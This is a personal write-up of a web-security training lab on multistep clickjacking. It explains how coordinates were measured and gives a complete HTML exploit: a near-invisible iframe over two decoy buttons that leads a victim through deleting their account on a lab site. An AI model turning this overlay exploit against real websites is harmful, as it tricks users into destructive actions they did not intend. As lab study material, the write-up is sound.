# Lab 5 — Clickjacking: Multistep clickjacking

**Level:** Practitioner | **Status:** Solved

Final lab in the topic. New wrinkle: "Delete account" requires **two clicks**, not one. Clicking "Delete account" on `/my-account` performs a full page navigation to `/my-account/delete` — a separate "Are you sure?" confirmation page with its own "Yes"/"No, take me back" buttons. Only clicking "Yes" there actually deletes the account.

## Approach

Since both pages load into the **same iframe** (the iframe itself navigates when the first invisible click fires), only **one iframe** is needed — but **two** separately-positioned decoy elements are, since the two target buttons sit at different coordinates on their respective pages:

- "Click me first" — over the initial Delete account button on `/my-account`
- "Click me next" — over where the Yes button will appear, only *after* that first click navigates the iframe

## Measurement (carried forward from the previous lab's hard-won lesson)

Resized the browser viewport to exactly match the iframe's dimensions (500×700) using Firefox's Responsive Design Mode (Ctrl+Shift+M) **before** measuring — confirmed via `window.innerWidth` that an earlier attempt had measured at the full 1920px window width by mistake, which would have given wrong coordinates.

```js
// Delete account button on /my-account
document.querySelector('button.button').getBoundingClientRect()
// → top:481, left:16, width:146, height:33

// Yes button on /my-account/delete — disambiguated from "No, take me back"
// since querySelector alone only returns the first match
[...document.querySelectorAll('button.button')].find(b => b.textContent.trim() === 'Yes').getBoundingClientRect()
// → top:277, left:183, width:120, height:33
```

## Exploit

```html
<style>
  iframe { position:relative; width:500px; height:700px; opacity:0.0001; z-index:2; }
  #first { position:absolute; top:481px; left:16px;  width:146px; height:33px; z-index:1; }
  #next  { position:absolute; top:277px; left:183px; width:120px; height:33px; z-index:1; }
</style>
<div id="first">Click me first</div>
<div id="next">Click me next</div>
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account"></iframe>
```

Both decoys exist in the DOM from the start, but only the first is "live" until the iframe navigates, at which point the second lines up with the newly-rendered Yes button.

## Mistake caught

The iframe's `src` ended up as `https://https://LAB-ID.web-security-academy.net//my-account` — a duplicated `https://` scheme plus a doubled slash, both leftover from careless editing — producing a "server IP address could not be found" error. Fixed by rewriting the URL cleanly as a single scheme/path.

## Lesson

For any multi-step/multi-page clickjacking attack, a single iframe can carry the victim through successive page navigations as long as each subsequent decoy's coordinates are measured on **the page that will be loaded at that point in the sequence**, not the page initially loaded — treat each step as needing its own independent `getBoundingClientRect()` measurement, always at the iframe's actual rendering width.

---

[← Lab 4](./lab-04.md) · [All Clickjacking labs](./README.md)
